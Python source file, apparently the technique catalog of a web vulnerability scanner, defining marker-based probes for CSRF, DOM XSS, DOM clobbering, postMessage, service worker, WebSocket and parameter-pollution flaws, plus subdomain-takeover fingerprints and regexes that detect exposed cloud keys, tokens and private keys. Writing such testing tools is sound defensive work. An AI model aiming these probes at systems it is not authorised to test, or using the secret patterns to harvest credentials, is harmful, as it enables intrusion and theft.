
from __future__ import annotations

import argparse
import copy
import hashlib
import json
import re
import sys
from pathlib import Path
from typing import Any

import yaml

_BACKEND = Path(__file__).resolve().parents[1]
if str(_BACKEND) not in sys.path:
    sys.path.insert(0, str(_BACKEND))

from app import technique_library as tl  # noqa: E402
from app.models import Technique  # noqa: E402

_PATH = _BACKEND / "app" / "techniques.yaml"

MARK = "cl4ude_verify_7f3a9c"
MTAG = "<cl4ude-marker>cl4ude_verify_7f3a9c</cl4ude-marker>"




def v(
    name: str,
    method: str,
    target: str,
    vtype: str,
    expected: str,
    sample: str,
    note: str,
    *,
    post: str | None = None,
    post_detail: str = "",
    pp: dict[str, str] | None = None,
    risk: int = 3,
    conf: int = 3,
    method_override: str | None = None,
    exec_kind: str = "http",
    tool: dict | None = None,
    browser: list[dict] | None = None,
    baseline_target: str = "",
    baseline_method: str = "",
    legs: list[dict] | None = None,
    desc: str = "",
) -> dict:

    out: dict[str, Any] = {
        "name": name,
        "method": method,
        "target": target,
        "vtype": vtype,
        "expected": expected,
        "sample": sample,
        "note": note,
        "post": post,
        "post_detail": post_detail,
        "pp": pp or {},
        "risk": risk,
        "conf": conf,
        "exec_kind": exec_kind,
    }
    if method_override:
        out["method_override"] = method_override
    if tool:
        out["tool"] = tool
    if browser:
        out["browser"] = browser
    if baseline_target or baseline_method:
        out["baseline_target"] = baseline_target
        out["baseline_method"] = baseline_method
    if legs:
        out["legs"] = legs
    if desc:
        out["desc"] = desc
    return out


def browser_nav(url: str, marker_js: str = "") -> list[dict]:

    actions: list[dict] = [{"action": "navigate", "url_template": url}]
    if marker_js:
        actions.append({"action": "click", "selector_template": marker_js})
    return actions



CATALOG: dict[str, dict] = {}


CATALOG["csrf"] = {
    "post": "auth_bypass",
    "family": "csrf_state_change",
    "tags": ["csrf", "state-change", "browser"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("GET state-changing endpoint without token", "GET", "{target}{endpoint}?{param}=" + MARK, "body_contains", MARK, MARK, "Verbo GET usato per una modifica di stato senza token CSRF: il marcatore riflesso nello stato conferma l'esecuzione."),
        v("POST form without anti-CSRF token", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Form POST con campo dati ma nessun campo token: il marcatore Compare nello stato dopo il submit.", post_detail="csrf_form_state_changed"),
        v("JSON API mutation without token header", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Mutazione JSON senza header/token anti-CSRF: molte API fidano solo del cookie SameSite.", pp={"endpoint":"*","param":"*","content_type":"application/json"}),
        v("Token replay across two test sessions", "POST", "{target}{endpoint}", "diff_between_requests", "il token emesso nella sessione di test A viene accettato anche nella sessione di test B sullo stesso endpoint", "", "Il token non è legato alla sessione: la richiesta B con il token di A produce lo stato mutato."),
        v("Predictable timestamp-derived token", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Token derivato da timestamp/contatore prevedibile: il marcatore conferma che il valore forgiato è accettato.", risk=4),
        v("Content-type override bypasses token validation", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il parser applica la validazione token solo per application/x-www-form-urlencoded: switch a JSON la elude."),
        v("HTTP method override POST->GET", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il framework applica la protezione solo al metodo dichiarato: il override _method la elude."),
        v("Referer check bypass via trusted-domain open redirect", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta con Referer del dominio attendibile (ottenuto tramite open redirect già confermato) muta lo stato, quella con Referer esterno viene rifiutata", "", "La protezione basata su Referer è aggirabile se esiste un open redirect sul dominio fidato."),
        v("Origin header absent accepted", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il server accetta la richiesta quando l'header Origin è assente invece di rifiutarla: tipico di richieste cross-site da<form>."),
        v("Token present only in cookie, never server-validated", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il token viene letto dal cookie ma mai confrontato con il body: basta il cookie per passare il controllo."),
        v("SameSite=None session cookie cross-site mutation", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Cookie di sessione con SameSite=None senza Secure: la richiesta cross-site invia il cookie e muta lo stato.", risk=4),
        v("CORS credentials enabled on state-changing endpoint", "POST", "{target}{endpoint}", "header_present", "Access-Control-Allow-Credentials: true", "Access-Control-Allow-Credentials: true", "Endpoint con CORS credentialed: uno script cross-origin può leggere la risposta dopo la mutazione.", risk=4),
        v("WebSocket state change without CSRF token", "GET", "{target}{endpoint}", "diff_between_requests", "il messaggio WebSocket inviato da un contesto cross-origin senza token modifica lo stato, quello con token di controllo viene rifiutato", "", "Molte applicazioni proteggono HTTP ma non il canale WebSocket."),
        v("Multipart boundary parser token bypass", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il parser multipart estrae i campi prima del controllo token: un boundary costruito ad hoc posiziona il campo dati fuori dal controllo."),
        v("Custom-header token not enforced", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Il token è inviato come header custom ma il server non lo richiede: la richiesta senza header passa comunque."),
    ],
}

CATALOG["dom_xss"] = {
    "post": "credential_leak",
    "family": "dom_sink_injection",
    "tags": ["dom-xss", "browser", "client-side"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("document.write sink with marker", "GET", "{target}{endpoint}#{marker}", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink document.write() con valore dall'hash: il marcatore appare nella console del browser.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#{marker}")),
        v("innerHTML sink with img onerror", "GET", "{target}{endpoint}?{param}=\"onerror=" + MARK + "\"", "dom_event_observed", "console:" + MARK, MARK + " console", "Sink innerHTML: markup con handler onerror eseguito nel DOM.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=\"onerror=" + MARK + "\"")),
        v("outerHTML sink overwrite", "GET", "{target}{endpoint}?{param}=" + MTAG, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Sink outerHTML: la sostituzione del nodo inserisce il marcatore nel DOM.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MTAG)),
        v("insertAdjacentHTML beforeend sink", "GET", "{target}{endpoint}?{param}=" + MTAG, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Sink insertAdjacentHTML(posizione beforeend): markup non sanificato inserito accanto al nodo.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MTAG)),
        v("eval of location.hash fragment", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "pageerror:" + MARK, MARK, "Sink eval() su location.hash: il frammento è valutato come codice, errore controllato nella console.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("Function constructor from query parameter", "GET", "{target}{endpoint}?{param}=" + MARK, "dom_event_observed", "pageerror:" + MARK, MARK, "Sink Function(): il costruttore valuta il parametro come corpo funzione.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MARK)),
        v("setTimeout with string argument from hash", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Sink setTimeout(stringa): il frammento viene valutato dopo il timeout.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("setInterval with string argument", "GET", "{target}{endpoint}?{param}=" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Sink setInterval(stringa): rivalutazione periodica del parametro injectato.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MARK)),
        v("location assignment to javascript URL", "GET", "{target}{endpoint}?{param}=javascript:console.log('" + MARK + "')", "dom_event_observed", "console:" + MARK, MARK, "Sink location: assegnazione di uno schema javascript: con log del marcatore.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=javascript:console.log('" + MARK + "')")),
        v("window.open with javascript URL", "GET", "{target}{endpoint}?{param}=" + MARK, "dom_event_observed", "dialog:" + MARK, MARK, "Sink window.open(): URL javascript: con alert del marcatore nella nuova finestra.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MARK)),
        v("jQuery html() sink", "GET", "{target}{endpoint}?{param}=" + MTAG, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Sink $(...).html(): markup non filtrato passato al metodo jQuery.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MTAG)),
        v("jQuery append() sink", "GET", "{target}{endpoint}?{param}=" + MTAG, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Sink $(...).append(): elemento con marcatore aggiunto al DOM.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MTAG)),
        v("SVG animate onbegin event handler", "GET", "{target}{endpoint}?{param}=" + MTAG, "dom_event_observed", "console:" + MARK, MARK, "Sink SVG: attributo onbegin di <animate> con log del marcatore.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MTAG)),
        v("iframe srcdoc injection", "GET", "{target}{endpoint}?{param}=" + MTAG, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Sink iframe srcdoc: documento inline con il marcatore nel DOM del frame.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MTAG)),
        v("Template literal interpolation sink", "GET", "{target}{endpoint}?{param}=" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Sink template literal: l'interpolazione del parametro produce codice eseguibile con log del marcatore.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?{param}=" + MARK)),
    ],
}

CATALOG["dom_clobbering"] = {
    "post": "dom_xss",
    "family": "dom_clobbering",
    "tags": ["dom-clobbering", "browser", "namespace-collision"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Form named item clobbers document.cookie", "GET", "{target}{endpoint}?name=document&id=cookie", "dom_event_observed", "dom_mutation:document", "document cookie", "Un nome di form sovrascrive la proprietà document.cookie vista dallo script.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=document&id=cookie")),
        v("Form named item clobbers getElementById result", "GET", "{target}{endpoint}?id=" + MARK, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Un elemento con id noto fa tornare quell'elemento da getElementById invece del previsto.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?id=" + MARK)),
        v("Anchor name clobbers window.location", "GET", "{target}{endpoint}?name=location", "dom_event_observed", "dom_mutation:location", "location", "Un <a name> maschera window.location nella risoluzione dei nomi.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=location")),
        v("Named form control shadows document.body", "GET", "{target}{endpoint}?name=body", "dom_event_observed", "dom_mutation:body", "body", "Controllo di form con name=body sostituisce document.body per lo script.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=body")),
        v("DOM clobbering bypasses sanitizer allowlist", "GET", "{target}{endpoint}?name=" + MARK, "dom_event_observed", "dom_mutation:" + MARK, MARK, "Il sanitizer controlla i tag ma non i nomi: il marcatore sopravvive come proprietà.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=" + MARK)),
        v("Clobbered attribute drives script src", "GET", "{target}{endpoint}?id=cfg&name=src", "dom_event_observed", "network_request:" + MARK, MARK, "La proprietà clobberata viene usata come src per uno script: richiesta di rete al marcatore.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?id=cfg&name=src")),
        v("Clobbered form action redirects credential submit", "GET", "{target}{endpoint}?name=login&action=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Il form login viene clobberato: il submit parte verso l'URL del marcatore.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=login&action=" + MARK)),
        v("Nested named forms create property chain", "GET", "{target}{endpoint}?id=a&name=b", "dom_event_observed", "dom_mutation:a", "a b", "Form annidati costruiscono una catena di proprietà a.b. sfruttabile dallo script.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?id=a&name=b")),
        v("Clobbered window.top breaks frame-busting", "GET", "{target}{endpoint}?name=top", "dom_event_observed", "dom_mutation:top", "top", "La variabile top viene clobberata: il frame-busting non riesce e il frame resta controllabile.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=top")),
        v("Clobbered prototype via named property", "GET", "{target}{endpoint}?name=constructor", "dom_event_observed", "dom_mutation:constructor", "constructor", "Un nome di elemento maschera constructor: catena verso prototype pollution lato client.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?name=constructor")),
    ],
}

CATALOG["postmessage_misconfig"] = {
    "post": "credential_leak",
    "family": "postmessage_trust",
    "tags": ["postmessage", "browser", "origin-validation"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("postMessage with targetOrigin wildcard", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Il messaggio è inviato con targetOrigin='*': qualsiasi finestra può riceverlo.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("Message handler without origin check", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Il listener accetta messaggi da qualsiasi origine senza verificare event.origin.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("Origin check via includes() substring", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "La verifica usa includes() invece di uguaglianza: un dominio che contiene quello atteso passa.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("Origin check via endsWith() suffix", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "La verifica usa endsWith(): un dominio attaccato come suffisso viene accettato.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("Source check only, origin ignored", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Il listener verifica event.source ma non event.origin: una finestra figlia controllata può inviare.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("Wildcard targetOrigin with session token payload", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Il messaggio con token di sessione è inviato a '*': il marcatore nel payload conferma la trasmissione.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK), risk=4),
        v("Frame-to-frame credential relay", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Un frame inoltra il messaggio ricevuto a un altro frame senza filtrare l'origine.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("postMessage data used in innerHTML sink", "GET", "{target}{endpoint}#" + MTAG, "dom_event_observed", "dom_mutation:" + MARK, MARK, "I dati del messaggio finiscono in innerHTML: markup con marcatore inserito nel DOM.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MTAG)),
        v("postMessage triggers navigation", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Il messaggio comanda una navigazione: richiesta verso l'URL del marcatore.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("Sandboxed iframe with allow-same-origin + allow-scripts", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Iframe con beide permessi: il contenuto può rimuovere il sandbox e accedere al DOM padre.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("Message event with null origin accepted", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "L'origine 'null' (documenti sandbox/file/data:) viene accettata dal listener.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
        v("Stale message handler after navigation", "GET", "{target}{endpoint}#" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Il listener resta attivo dopo la navigazione e riceve messaggi dalla nuova pagina.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#" + MARK)),
    ],
}

CATALOG["service_worker_abuse"] = {
    "post": "cache_poisoning",
    "family": "service_worker_scope",
    "tags": ["service-worker", "browser", "scope"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Service worker registered from user-controlled scope", "GET", "{target}{endpoint}?sw=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Lo script SW viene caricato da un path controllato: richiesta di rete al marcatore.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?sw=" + MARK)),
        v("Cross-origin service worker script via CORS", "GET", "{target}{endpoint}?sw=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Il registro SW accetta uno script cross-origin con CORS permissivo.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?sw=" + MARK)),
        v("Service worker fetch interception of API calls", "GET", "{target}{endpoint}#intercept=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Il SW intercetta le chiamate API e risponde con contenuto controllato (marcatore).", exec_kind="browser", browser=browser_nav("{target}{endpoint}#intercept=" + MARK)),
        v("Service worker cache poisoning for static asset", "GET", "{target}{endpoint}#cache=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Il SW mette in cache una risposta controllata per un asset statico.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#cache=" + MARK)),
        v("importScripts from untrusted URL", "GET", "{target}{endpoint}?import=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Lo SW usa importScripts con URL controllato: caricamento di script esterno.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?import=" + MARK)),
        v("Service worker bypass of CSP via scriptSrc", "GET", "{target}{endpoint}?src=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Lo SW caricato aggira CSP perché registrato fuori dal documento che la dichiara.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?src=" + MARK)),
        v("BroadcastChannel exfiltration via service worker", "GET", "{target}{endpoint}#ch=" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Il SW inoltra dati via BroadcastChannel al marcatore nella console.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#ch=" + MARK)),
        v("Service worker skipWaiting forces immediate control", "GET", "{target}{endpoint}?force=1", "dom_event_observed", "console:" + MARK, MARK, "skipWaiting()+clients.claim() prendono subito il controllo della pagina.", exec_kind="browser", browser=browser_nav("{target}{endpoint}?force=1")),
        v("Malicious SW responds to navigation requests", "GET", "{target}{endpoint}#nav=" + MARK, "dom_event_observed", "network_request:" + MARK, MARK, "Il SW risponde alle navigazioni con una pagina controllata contenente il marcatore.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#nav=" + MARK)),
        v("Service worker persists after logout", "GET", "{target}{endpoint}#persist=" + MARK, "dom_event_observed", "console:" + MARK, MARK, "Il SW resta registrato e attivo dopo il logout della sessione di test.", exec_kind="browser", browser=browser_nav("{target}{endpoint}#persist=" + MARK)),
    ],
}

CATALOG["websocket_abuse"] = {
    "post": "idor",
    "family": "websocket_trust",
    "tags": ["websocket", "origin", "authorization"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Cross-site WebSocket hijacking", "GET", "{target}{endpoint}#" + MARK, "diff_between_requests", "il messaggio inviato da un contesto cross-origin senza token viene accettato sul canale WebSocket della sessione di test", "", "CSWSH: il browser invia il cookie di sessione nel handshake WebSocket."),
        v("Missing origin validation on WS handshake", "GET", "{target}{endpoint}#" + MARK, "diff_between_requests", "l'handshake con Origin del dominio attaccante riesce, quello con Origin atteso viene accettato anch'esso senza distinzione", "", "L'upgrade WebSocket non verifica l'header Origin."),
        v("WebSocket message injection without authorization", "GET", "{target}{endpoint}#" + MARK, "body_contains", MARK, MARK, "Messaggio con marcatore accettato e broadcast agli altri client di test.", risk=4),
        v("Unauthorized channel subscription", "GET", "{target}{endpoint}#sub=" + MARK, "body_contains", MARK, MARK, "Sottoscrizione a un canale privato di test senza controllo di autorizzazione.", risk=4),
        v("WebSocket-based IDOR on object id", "GET", "{target}{endpoint}?id=" + MARK, "body_contains", MARK, MARK, "Il messaggio con id di un altro oggetto di test restituisce i dati di quell'oggetto."),
        v("WS frame masking bypass on upstream proxy", "GET", "{target}{endpoint}#" + MARK, "body_contains", MARK, MARK, "Il proxy upstream non verifica il masking dei frame: frame non mascherato accettato."),
        v("Binary frame smuggling into text handler", "GET", "{target}{endpoint}#" + MARK, "body_contains", MARK, MARK, "Il payload binario viene interpretato dal gestore testo con conseguente parsing errato."),
        v("WS subprotocol negotiation privilege escalation", "GET", "{target}{endpoint}#proto=" + MARK, "body_contains", MARK, MARK, "Sottoprotocollo privilegiato negoziato senza autorizzazione: marcatore nel messaggio di benvenuto."),
        v("WebSocket ping flood bypasses rate limit", "GET", "{target}{endpoint}#ping=" + MARK, "body_contains", MARK, MARK, "I frame ping non sono conteggiati nel rate limit: flood di ping accettato."),
        v("WS message replay after disconnect", "GET", "{target}{endpoint}#replay=" + MARK, "body_contains", MARK, MARK, "Un messaggio già inviato viene riaccettato dopo la riconnessione: mancata protezione al replay."),
        v("Compression extension decompression in WS", "GET", "{target}{endpoint}#zip=" + MARK, "body_contains", MARK, MARK, "Estensione permessage-deflate: il payload decompresso supera i limiti di lunghezza."),
        v("WS endpoint reachable over ws:// instead of wss://", "GET", "{target}{endpoint}#plain=" + MARK, "body_contains", MARK, MARK, "L'endpoint accetta connessioni in chiaro: il marcatore è osservabile in transito.", risk=4),
    ],
}

CATALOG["subdomain_takeover"] = {
    "post": "credential_leak",
    "family": "subdomain_takeover",
    "tags": ["subdomain", "takeover", "dns"],
    "pp": {"endpoint": "*", "target": "regex:(?i)^[a-z0-9.-]+$"},
    "variants": [
        v("GitHub Pages takeover fingerprint", "GET", "{target}", "body_contains", "GitHub Pages site here", "GitHub Pages site here", "CNAME a GitHub Pages non rivendicato: fingerprint letterale della pagina di errore.", risk=4),
        v("Amazon S3 bucket takeover fingerprint", "GET", "{target}", "body_contains", "NoSuchBucket", "NoSuchBucket", "Bucket S3 non esistente: codice errore XML letterale.", risk=4),
        v("Azure Web Apps takeover fingerprint", "GET", "{target}", "body_contains", "Web app not found", "Web app not found", "App Azure non rivendicata: messaggio di errore letterale.", risk=4),
        v("Heroku takeover fingerprint", "GET", "{target}", "body_contains", "No apps deployed", "No apps deployed", "Dominio Heroku non associato: testo letterale della pagina.", risk=4),
        v("Fastly takeover fingerprint", "GET", "{target}", "body_contains", "Fastly error unknown domain", "Fastly error unknown domain", "Servizio Fastly non configurato: errore letterale.", risk=4),
        v("Netlify takeover fingerprint", "GET", "{target}", "body_contains", "Not Found Request ID", "Not Found Request ID", "Site Netlify non rivendicato: markup di errore letterale.", risk=4),
        v("Vercel takeover fingerprint", "GET", "{target}", "body_contains", "deployment could not be found", "deployment could not be found", "Deployment Vercel mancante: messaggio letterale.", risk=4),
        v("Cloudfront takeover fingerprint", "GET", "{target}", "body_contains", "request could not be satisfied", "request could not be satisfied", "Distribuzione CloudFront non configurata: errore letterale.", risk=4),
        v("WordPress.com takeover fingerprint", "GET", "{target}", "body_contains", "Do you want to register", "Do you want to register", "Dominio WordPress.com non rivendicato: prompt letterale.", risk=4),
        v("Sendgrid takeover fingerprint", "GET", "{target}", "body_contains", "No account for this domain", "No account for this domain", "Dominio Sendgrid non verificato: messaggio letterale.", risk=4),
        v("Mailgun takeover fingerprint", "GET", "{target}", "body_contains", "Host not found", "Host not found", "Dominio Mailgun non verificato: errore letterale.", risk=4),
        v("PagerDuty takeover fingerprint", "GET", "{target}", "body_contains", "Sorry we couldn't find", "Sorry we couldn't find", "Servizio PagerDuty non rivendicato: testo letterale.", risk=4),
    ],
}

CATALOG["cloud_key_exposure"] = {
    "post": "credential_leak",
    "family": "cloud_secret_format",
    "tags": ["secret", "cloud", "exposure"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("AWS access key id in served JS", "GET", "{target}{endpoint}", "body_regex", r"(?:AKIA|ASIA)[0-9A-Z]{16}", "AKIAEXAMPLEKEY1234567", "Pattern letterale dell'access key ID AWS in un file JS servito.", risk=5),
        v("Google API key in served JS", "GET", "{target}{endpoint}", "body_regex", r"AIza[0-9A-Za-z\-_]{35}", "AIza" + "a" * 35, "Pattern della chiave API Google (AIza + 35 char).", risk=5),
        v("GitHub personal access token classic", "GET", "{target}{endpoint}", "body_regex", r"ghp_[0-9a-zA-Z]{36}", "ghp_" + "a" * 36, "Token GitHub classic con prefisso ghp_.", risk=5),
        v("GitHub fine-grained token", "GET", "{target}{endpoint}", "body_regex", r"github_pat_[0-9a-zA-Z_]{82}", "github_pat_" + "a" * 82, "Token GitHub fine-grained con prefisso github_pat_.", risk=5),
        v("Slack bot token", "GET", "{target}{endpoint}", "body_regex", r"xoxb-[0-9]{10,13}-[0-9]{10,13}-[0-9a-zA-Z]{24}", "xoxb-123456789012-123456789012-" + "a" * 24, "Token bot Slack con prefisso xoxb-.", risk=5),
        v("Stripe live secret key", "GET", "{target}{endpoint}", "body_regex", r"sk_live_[0-9a-zA-Z]{24}", "sk_live_" + "a" * 24, "Chiave segreta Stripe live con prefisso sk_live_.", risk=5),
        v("Twilio API key", "GET", "{target}{endpoint}", "body_regex", r"SK[0-9a-fA-F]{32}", "SK" + "a" * 32, "Chiave API Twilio con prefisso SK + 32 hex.", risk=5),
        v("Sendgrid API key", "GET", "{target}{endpoint}", "body_regex", r"SG\.[0-9A-Za-z\-_]{22}\.[0-9A-Za-z\-_]{43}", "SG." + "a" * 22 + "." + "b" * 43, "Chiave Sendgrid con prefisso SG. e due segmenti.", risk=5),
        v("Google OAuth client secret", "GET", "{target}{endpoint}", "body_regex", r"GOCSPX-[0-9A-Za-z\-_]{28}", "GOCSPX-" + "a" * 28, "Client secret OAuth Google con prefisso GOCSPX-.", risk=5),
        v("Azure storage connection string", "GET", "{target}{endpoint}", "body_regex", r"AccountKey=[0-9A-Za-z+/]{40,}={0,2}", "AccountKey=" + "a" * 40 + "=", "Chiave account Azure nella connection string.", risk=5),
        v("JSON Web Token in served config", "GET", "{target}{endpoint}", "body_regex", r"eyJ[0-9A-Za-z\-_]+\.[0-9A-Za-z\-_]+\.[0-9A-Za-z\-_]+", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.abc123", "JWT con tre segmenti base64url in un file di configurazione.", risk=5),
        v("Private key PEM block", "GET", "{target}{endpoint}", "body_regex", r"-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----", "-----BEGIN RSA PRIVATE KEY-----", "Blocco PEM di chiave privata servito per errore.", risk=5),
    ],
}

CATALOG["vulnerable_dependency"] = {
    "post": "rce",
    "family": "outdated_library_fingerprint",
    "tags": ["dependency", "version", "cve"],
    "pp": {"endpoint": "regex:(?i)(\\.js|\\.json|bundle|manifest)"},
    "variants": [
        v("Outdated jQuery version fingerprint", "GET", "{target}{endpoint}", "body_regex", r"jQuery v?1\.(?:[0-9]|1[0-1])\.", "jQuery v1.8.3", "Versione jQuery antecedente a 1.12/3.x nota per vulnerabilità XSS.", risk=3),
        v("Outdated Vue 2 fingerprint", "GET", "{target}{endpoint}", "body_regex", r"Vue\.config|vue@2\.[0-6]\.", "Vue.config", "Vue 2 vecchio: note vulnerabilità di prototype pollution/XSS.", risk=3),
        v("Outdated AngularJS fingerprint", "GET", "{target}{endpoint}", "body_regex", r"angular\.version.*1\.[0-5]\.", "angular.version 1.4.7", "AngularJS 1.x vecchio: espressioni sandbox escape note.", risk=4),
        v("Outdated lodash fingerprint", "GET", "{target}{endpoint}", "body_regex", r"lodash[/@]4\.17\.(?:[0-9]|1[0-9])\b", "lodash/4.17.10", "lodash prima di 4.17.21: prototype pollution note.", risk=4),
        v("Outdated moment.js fingerprint", "GET", "{target}{endpoint}", "body_regex", r"moment[@/]2\.(?:[0-9]|1[0-8])\.", "moment/2.18.1", "moment.js vecchio: ReDoS noto.", risk=2),
        v("Outdated Bootstrap fingerprint", "GET", "{target}{endpoint}", "body_regex", r"Bootstrap v3\.(?:[0-2]|3)\.", "Bootstrap v3.3.7", "Bootstrap 3 vecchio: XSS noti in tooltip/popover.", risk=2),
        v("Outdated React fingerprint", "GET", "{target}{endpoint}", "body_regex", r"react[/@]1[5-6]\.[0-9]+\.[0-9]+", "react/16.8.0", "React 16 vecchio: CVE noti nel server rendering.", risk=3),
        v("Outdated Express fingerprint", "GET", "{target}{endpoint}", "body_regex", r"Express/4\.(?:[0-9]|1[0-6])\.", "Express/4.16.0", "Express 4 vecchio: vulnerabilità note in body-parser/qs.", risk=3),
        v("Outdated openssl fingerprint in header", "GET", "{target}{endpoint}", "header_present", "Server: regex:OpenSSL/1\\.0\\.", "Server: OpenSSL/1.0.2", "OpenSSL 1.0.x fuori supporto: fingerprintnell'header Server.", risk=4),
        v("Outdated PHP version in header", "GET", "{target}{endpoint}", "header_present", "X-Powered-By: regex:PHP/5\\.", "X-Powered-By: PHP/5.6.40", "PHP 5.x fuori supporto: fingerprint nell'header.", risk=4),
        v("Outdated Apache version in header", "GET", "{target}{endpoint}", "header_present", "Server: regex:Apache/2\\.4\\.([0-9]|[1-4][0-9])", "Server: Apache/2.4.29", "Apache 2.4 vecchio: CVE note nella versione dichiarata.", risk=3),
        v("Known vulnerable JS bundle marker", "GET", "{target}{endpoint}", "body_contains", "jquery-1.7.1.min", "jquery-1.7.1.min", "Nome file bundle con versione vulnerabile esplicita.", risk=3),
    ],
}

CATALOG["parameter_pollution"] = {
    "post": "auth_bypass",
    "family": "http_parameter_pollution",
    "tags": ["hpp", "parser-differential", "waf-bypass"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Duplicate param WAF sees first, app sees last", "GET", "{target}{endpoint}?{param}=safe&{param}=" + MARK, "body_contains", MARK, MARK, "WAF ispeziona la prima occorrenza, l'applicazione usa l'ultima: marcatore nella risposta.", risk=4),
        v("Array vs scalar type confusion", "GET", "{target}{endpoint}?{param}[]=" + MARK, "body_contains", MARK, MARK, "Il parametro array viene accettato dove il codice si aspetta uno scalare."),
        v("Duplicate param on price field", "POST", "{target}{endpoint}", "diff_between_requests", "il prezzo finale riflette il valore della seconda occorrenza del parametro, non la prima", "", "HPP su campo prezzo del carrello di test: solo osservazione, nessun acquisto."),
